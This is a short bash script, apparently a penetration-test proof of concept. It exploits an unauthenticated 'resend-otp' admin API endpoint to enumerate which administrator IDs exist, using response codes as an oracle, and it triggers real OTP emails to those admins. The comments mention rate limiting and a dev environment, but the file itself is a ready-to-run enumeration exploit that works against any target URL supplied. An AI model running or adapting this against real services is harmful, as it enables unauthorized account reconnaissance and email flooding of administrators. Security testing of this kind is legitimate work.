#!/usr/bin/env bash
# 后台管理 API: POST /api/v1/admin/resend-otp 未鉴权 → 管理员 ID 存在性 oracle + 无限 OTP 邮件
# 用法: BASE=https://bo-api-dev.<主域> ./bo-api-admin-resend-otp-id-enum.sh
# 注意: 对存在的 id 会真的向管理员邮箱发信，扫描时控制频率（<=1 rps），只扫必要区间。

set -u
BASE="${BASE:?export BASE=https://bo-api-<env>.<主域>}"
OUT="${OUT:-adminids.out}"
mkdir -p "$(dirname "$OUT")" 2>/dev/null || true
: > "$OUT"

probe() {
  local id="$1" code body
  body=$(mktemp)
  code=$(curl -sk --noproxy '*' -o "$body" -w '%{http_code}' \
    -X POST "$BASE/api/v1/admin/resend-otp" \
    -H 'Content-Type: application/json' \
    -d "{\"authenticatedAdminId\":$id}")
  local errcode
  errcode=$(python3 - "$body" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]))
except Exception:
    print("NON_JSON"); raise SystemExit
e=d.get("errors")
if isinstance(e, dict) and e.get("code") is not None:
    print(e["code"])
elif isinstance(e, list) and e:
    print("ERRORS_LIST")
elif d.get("code") is not None:
    print(d["code"])
else:
    print("OK")
PY
)
  rm -f "$body"
  local verdict
  case "$code:$errcode" in
    200:OK)            verdict=EXISTS ;;
    400:3005)          verdict=NOT_EXISTS ;;
    400:1002)          verdict=DTO_REJECTED ;;
    *)                 verdict=UNKNOWN ;;
  esac
  printf 'id=%-6s http=%s err=%s -> %s\n' "$id" "$code" "$errcode" "$verdict" | tee -a "$OUT"
}

# 1) 边界与已知值对照
for id in 0 -1 1 2 3; do probe "$id"; sleep 0.5; done

# 2) 线性枚举（按需改区间；命中即 EXISTS，会真实发信）
for id in $(seq 4 20) 99999; do probe "$id"; sleep 0.5; done

echo "---- 命中(EXISTS) ----"
grep '-> EXISTS' "$OUT" || echo "(none)"
